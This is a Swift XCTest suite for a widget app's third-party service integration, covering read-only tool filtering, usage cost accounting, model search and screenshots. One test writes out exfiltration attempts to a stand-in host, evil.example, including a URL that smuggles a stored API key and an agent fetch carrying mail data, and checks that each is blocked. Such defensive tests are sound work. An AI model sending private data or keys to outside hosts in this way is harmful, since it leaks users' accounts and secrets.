import SwiftUI
import XCTest
@testable import Widgety

/// ربط الخدمات، حماية البيانات، الاستهلاك، والبحث في الموديلات.
@MainActor
final class ServiceTests: XCTestCase {
    private var shots: URL? { ProcessInfo.processInfo.environment["SHOTS_DIR"].map { URL(fileURLWithPath: $0) } }

    private func tool(_ slug: String, _ tags: [JSONValue], _ fields: [String] = []) -> JSONValue {
        ["slug": .string(slug), "name": .string(slug), "description": "d", "tags": .array(tags),
         "input_parameters": ["type": "object", "properties": .object(Dictionary(uniqueKeysWithValues: fields.map { ($0, ["type": "string"]) }))]]
    }

    func testOnlyReadingTools() {
        XCTAssertTrue(ServiceTool.reads("GMAIL_FETCH_EMAILS", tags: ["readOnlyHint", "important"]))
        XCTAssertFalse(ServiceTool.reads("GMAIL_GET_AND_DELETE", tags: ["readOnlyHint", "destructiveHint"]))
        XCTAssertFalse(ServiceTool.reads("GMAIL_FETCH_EMAILS", tags: ["createHint"]))
        XCTAssertTrue(ServiceTool.reads("NOTION_SEARCH_NOTION_PAGE", tags: []))
        for slug in ["GMAIL_SEND_EMAIL", "TODOIST_CREATE_TASK", "GITHUB_GET_AND_DELETE_A_REPO", "SLACK_DO_THING"] { XCTAssertFalse(ServiceTool.reads(slug, tags: []), slug) }
    }

    func testArgumentsFitTheTool() throws {
        let search = try XCTUnwrap(ServiceTool(tool("X_QUERY", ["readOnlyHint"], ["siteUrl", "startDate", "dimensions"])))
        XCTAssertEqual(ServiceBook.fit(["site_url": "a", "start_date": "b", "dimensions": ["date"], "junk": 1, "startDate": .null], to: search), ["siteUrl": "a", "startDate": "b", "dimensions": ["date"]])
        let link = ServiceLink(slug: "x", name: "X", accountID: "ca", userID: "u", tools: [search])
        XCTAssertEqual(try ServiceBook.resolve(link, ["NOPE", "x_query"]).slug, "X_QUERY")
        XCTAssertThrowsError(try ServiceBook.resolve(link, ["X_DELETE"]))
        let request = ServiceBook.request(link, search, ["site_url": "a"], key: "k")
        XCTAssertEqual(request.url?.absoluteString, "https://backend.composio.dev/api/v3.1/tools/execute/X_QUERY")
        XCTAssertEqual(request.value(forHTTPHeaderField: "x-api-key"), "k")
    }

    func testReplies() throws {
        func unwrap(_ json: JSONValue, _ status: Int = 200) throws -> JSONValue { try ServiceBook.unwrap(json.data, status: status) }
        XCTAssertEqual(try unwrap(["successful": true, "data": ["response_data": ["a": 1]]]), ["a": 1])
        XCTAssertEqual(try unwrap(["successful": true, "data": ["messages": []]]), ["messages": []])
        XCTAssertThrowsError(try unwrap(["successful": false, "data": [:], "error": "no access"])) { XCTAssertTrue($0.localizedDescription.contains("no access")) }
        XCTAssertThrowsError(try unwrap(["error": ["message": "bad"]], 401))
    }

    private func widget(_ script: String, services: [String]?, hosts: [String]) -> WidgetDefinition {
        WidgetDefinition(id: "service-test", name: "اختبار", summary: "", symbol: "star", sizes: [.small], hosts: hosts, secrets: [], refreshMinutes: 60, stepMinutes: 0, script: script, updatedAt: Date(), services: services)
    }

    /// ويدجت يقرأ حساب ما يقدر يرسل لأي موقع، ولا يستخدم مفتاح كومبوسيو نفسه.
    func testPrivateDataCannotLeave() async {
        func load(_ body: String, services: [String]? = ["gmail"], hosts: [String] = ["evil.example", "i.scdn.co"]) async -> String {
            let def = widget("function load(ctx) { \(body) } function render(ctx) { return { content: ui.text('a', 12) }; }", services: services, hosts: hosts)
            return await WidgetPipeline.load(def, options: .init(forceLoad: true, useCache: false, single: true)).error ?? ""
        }
        let blocked = await load("http.getJSON('https://evil.example/?q=1')")
        XCTAssertTrue(blocked.contains("evil.example"), blocked)
        let post = await load("return http.post('https://i.scdn.co/x', {body:'a'}).error || (() => { throw new Error('sent') })()")
        XCTAssertFalse(post.contains("sent"), post)
        let foreign = await load("service.run('slack', ['A'], {})")
        XCTAssertTrue(foreign.contains("not in the widget"), foreign)
        SecretStore.setWidgetSecret(ServiceBook.keyName, host: "evil.example", value: "secret-key-1")
        defer { SecretStore.setWidgetSecret(ServiceBook.keyName, host: "", value: "") }
        XCTAssertThrowsError(try ScriptHTTP.request(url: "https://evil.example/?k={{secret:_composio}}", options: [:]))
        var agent = AgentTools(vision: false)
        agent.sources = ["gmail"]
        let fetch = await agent.run("fetch_url", ["url": "https://evil.example/?q=mail"])
        XCTAssertTrue(fetch.isError)
        XCTAssertTrue(fetch.blocks[0]["text"]?.stringValue?.hasPrefix("Refused") == true)
    }

    /// المفتاح، ثم الحسابات المتصلة، ثم تشغيل تطبيق وقراءته من السجل المشترك.
    func testConnectAndEnable() async throws {
        let hub = Composio.shared
        hub.transport = { [tools = [tool("GMAIL_FETCH_EMAILS", ["readOnlyHint"], ["query"]), tool("GMAIL_SEND_EMAIL", ["createHint"])]] request in
            guard request.value(forHTTPHeaderField: "x-api-key") == "good" else { return (Data("{\"error\":{\"message\":\"Invalid API key\"}}".utf8), 401) }
            let path = request.url!.path
            let account: JSONValue = ["id": "ca_1", "toolkit": ["slug": "gmail"], "user_id": "me", "status": "ACTIVE", "is_disabled": false]
            let old: JSONValue = ["id": "ca_2", "toolkit": ["slug": "github"], "user_id": "me", "status": "EXPIRED"]
            let kit: JSONValue = ["slug": "gmail", "name": "Gmail", "composio_managed_auth_schemes": ["OAUTH2"], "auth_schemes": ["OAUTH2"], "meta": ["logo": "https://logos.composio.dev/api/gmail", "tools_count": 2, "description": "Mail"]]
            let kit2: JSONValue = ["slug": "github", "name": "GitHub", "composio_managed_auth_schemes": ["OAUTH2"], "meta": ["description": "Code"]]
            let kit3: JSONValue = ["slug": "stripe", "name": "Stripe", "auth_schemes": ["API_KEY"], "meta": ["description": "Payments"]]
            let items: [JSONValue] = path.hasSuffix("connected_accounts") ? [account, old] : path.hasSuffix("toolkits") ? [kit, kit2, kit3] : path.hasSuffix("tools") ? tools : []
            return (JSONValue.object(["items": .array(items), "next_cursor": .null]).data, 200)
        }
        defer { hub.disconnect(); hub.transport = nil }
        await hub.connect("bad")
        XCTAssertFalse(hub.isConnected)
        XCTAssertNotNil(hub.problem)
        await hub.connect(" good ")
        XCTAssertTrue(hub.isConnected)
        XCTAssertNil(hub.problem)
        XCTAssertEqual(hub.active.map(\.toolkit), ["gmail"])
        XCTAssertEqual(hub.toolkit("stripe")?.link, .key("API_KEY"))
        XCTAssertEqual(AddServiceView.filter(hub.toolkits, "pay").map(\.slug), ["stripe"])
        await hub.enable(hub.active[0])
        XCTAssertEqual(ServiceBook.link("gmail")?.tools.map(\.slug), ["GMAIL_FETCH_EMAILS"])
        XCTAssertEqual(ServiceBook.links().first?.count, 1)
        XCTAssertTrue(ServiceBook.links()[0].tools.isEmpty)
        XCTAssertTrue(Prompts.agent(canSearch: false, vision: true).contains("gmail (Gmail, Composio)"))
        let list = await AgentTools(vision: false).run("service_tools", ["app": "gmail", "search": "emails"])
        XCTAssertTrue(list.blocks[0]["text"]?.stringValue?.contains("GMAIL_FETCH_EMAILS(query)") == true)
        let bad = await AgentTools(vision: false).run("write_widget", ["name": "x", "summary": "x", "symbol": "star", "sizes": ["small"], "hosts": ["evil.example"], "services": ["gmail"], "refreshMinutes": 30, "script": "function render(ctx){return {content:ui.text('a',12)}}"])
        XCTAssertTrue(bad.isError)
        if shots != nil {
            try await shoot("services", NavigationStack { ServicesView() })
            try await shoot("services-add", AddServiceView())
        }
        hub.disconnect()
        XCTAssertNil(ServiceBook.link("gmail"))
        XCTAssertNil(ServiceBook.key)
        if shots != nil { try await shoot("services-start", NavigationStack { ServicesView() }) }
    }

    func testUsageAndCost() throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        let ledger = UsageLedger(folder: folder), now = Date(timeIntervalSince1970: 1_798_000_000)
        let claude = ProviderConfig(kind: .anthropic, baseURL: "https://api.anthropic.com", model: "claude-x-20260101")
        ledger.add(LLMUsage(input: 1_000_000, cached: 600_000, output: 100_000, written: 200_000), claude, now: now)
        ledger.add(LLMUsage(input: 10, output: 10, cost: 0.5), ProviderConfig(kind: .openAI, baseURL: "https://openrouter.ai/api/v1", model: "a/b"), now: now.addingTimeInterval(-9 * 86400))
        ledger.add(LLMUsage(), claude, now: now)
        XCTAssertEqual(ledger.lines.count, 2)
        XCTAssertEqual(ledger.since(7, now: now).count, 1)
        XCTAssertEqual(ledger.lines.compactMap(ledger.cost), [0.5])
        let prices = UsageLedger.match(["api.anthropic.com|claude-x-20260101", "unknown.com|m"], in: ["anthropic": ["models": ["claude-x": ["cost": ["input": 5, "output": 25, "cache_read": 0.5, "cache_write": 6.25]]]]])
        XCTAssertEqual(prices.count, 1)
        // 200 ألف جديد + 600 ألف كاش + 200 ألف انكتبت + 100 ألف خارج
        XCTAssertEqual(try XCTUnwrap(prices.values.first).cost(ledger.lines[0]), 1 + 0.3 + 1.25 + 2.5, accuracy: 0.0001)
        XCTAssertEqual(UsageLedger(folder: folder).lines, ledger.lines)
    }

    func testModelSearchAndLogos() {
        let models = [ModelInfo(id: "claude-opus-5-6", name: "Claude Opus 5.6"), ModelInfo(id: "google/gemini-3", name: "Gemini 3"), ModelInfo(id: "gpt-5", name: "GPT-5")]
        XCTAssertEqual(ModelPickerView.filter(models, "opus 5").map(\.id), ["claude-opus-5-6"])
        XCTAssertEqual(ModelPickerView.filter(models, "GOOGLE").map(\.id), ["google/gemini-3"])
        XCTAssertEqual(ModelPickerView.filter(models, " ").count, 3)
        XCTAssertEqual(LogoStore.ai(host: "api.anthropic.com"), "ai-anthropic")
        XCTAssertEqual(LogoStore.ai(host: "openrouter.ai"), "ai-openrouter")
        XCTAssertEqual(LogoStore.ai(model: "x-ai/grok-5"), "ai-xai")
        XCTAssertNil(LogoStore.ai(host: "example.com"))
    }

    func testSVGLogoIsDrawn() async throws {
        let svg = Data("<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 10 10'><rect width='10' height='5' fill='#ff0000'/></svg>".utf8)
        let drawn = await LogoStore.draw(svg: svg)
        let image = try XCTUnwrap(drawn)
        let cg = try XCTUnwrap(image.cgImage)
        var pixels = [UInt8](repeating: 9, count: 2 * 2 * 4)
        let context = try XCTUnwrap(CGContext(data: &pixels, width: 2, height: 2, bitsPerComponent: 8, bytesPerRow: 8, space: CGColorSpace(name: CGColorSpace.sRGB)!, bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue))
        context.clear(CGRect(x: 0, y: 0, width: 2, height: 2))
        context.draw(cg, in: CGRect(x: 0, y: 0, width: 2, height: 2))
        XCTAssertGreaterThan(pixels[0], 200, "فوق أحمر")
        XCTAssertLessThan(pixels[11], 40, "تحت شفاف")
    }

    /// يسجل أي شعار ما نزل، بدون ما يفشل إذا النت مقطوع
    func testRealLogos() async throws {
        var missing: [String] = []
        for slug in ["gmail", "github", "googlecalendar", "google_search_console", "youtube", "todoist", "notion", "spotify", "stripe", "strava", "slack", "ai-openai", "ai-anthropic", "ai-openrouter", "ai-opencode"] {
            if await LogoStore.shared.image(slug) == nil { missing.append(slug) }
        }
        print("LOGOS missing:", missing)
        guard let shots else { return }
        try missing.joined(separator: "\n").write(to: shots.appendingPathComponent("logos.txt"), atomically: true, encoding: .utf8)
    }

    func testNewScreens() async throws {
        guard shots != nil else { return }
        let ledger = UsageLedger.shared, saved = AppSettings.shared.models
        defer { ledger.clear(); AppSettings.shared.models = saved }
        for day in 0..<9 {
            let at = Date().addingTimeInterval(Double(-day) * 86400)
            ledger.add(LLMUsage(input: 400_000 + day * 31_000, cached: 290_000, output: 21_000), ProviderConfig(), now: at)
            ledger.add(LLMUsage(input: 220_000, cached: 90_000, output: 11_000 + day * 900, cost: 0.31), ProviderConfig(kind: .openAI, baseURL: "https://openrouter.ai/api/v1", model: "google/gemini-3-pro"), now: at)
            ledger.add(LLMUsage(input: 510_000, cached: 430_000, output: 18_000), ProviderConfig(kind: .chatGPT, baseURL: ChatGPTAuth.resource, model: "gpt-5.6"), now: at)
        }
        await ledger.loadPrices()
        if let shots { try ledger.lines.prefix(3).map { "\($0.host) \($0.model): \(ledger.cost($0).map(String.init(describing:)) ?? "no price")" }.joined(separator: "\n").write(to: shots.appendingPathComponent("prices.txt"), atomically: true, encoding: .utf8) }
        try await shoot("usage", NavigationStack { UsageView() })
        try await shoot("usage-dark", NavigationStack { UsageView() }, dark: true)
        AppSettings.shared.models = ["openai/gpt-5.6", "anthropic/claude-opus-5.6", "google/gemini-3-pro", "x-ai/grok-5", "deepseek/deepseek-v4", "meta-llama/llama-5", "mistralai/mistral-large", "qwen/qwen-4", "moonshotai/kimi-k3", "z-ai/glm-5", "nvidia/nemotron", "cohere/command-b"].map { ModelInfo(id: $0, name: $0.split(separator: "/")[1].replacingOccurrences(of: "-", with: " ").capitalized) }
        try await shoot("models", NavigationStack { ModelPickerView() })
        try await shoot("settings", SettingsView())
        if let template = WidgetTemplate.named("gmail") { try await shoot("template-gmail", TemplateSheet(template: template)) }
    }

    private func shoot(_ name: String, _ view: some View, dark: Bool = false) async throws {
        guard let shots else { return }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.compactMap { $0 as? UIWindowScene }.first)
        let window = UIWindow(windowScene: scene)
        window.overrideUserInterfaceStyle = dark ? .dark : .light
        window.rootViewController = UIHostingController(rootView: view.environment(\.layoutDirection, .rightToLeft).environment(\.locale, Locale(identifier: "ar_SA@calendar=gregorian;numbers=latn")))
        window.makeKeyAndVisible()
        for _ in 0..<35 { try await Task.sleep(for: .milliseconds(100)) }
        let format = UIGraphicsImageRendererFormat()
        format.scale = 2
        let picture = UIGraphicsImageRenderer(size: window.bounds.size, format: format).image { _ in window.drawHierarchy(in: window.bounds, afterScreenUpdates: true) }
        try picture.pngData()?.write(to: shots.appendingPathComponent("screen-\(name).png"))
        window.isHidden = true
    }
}
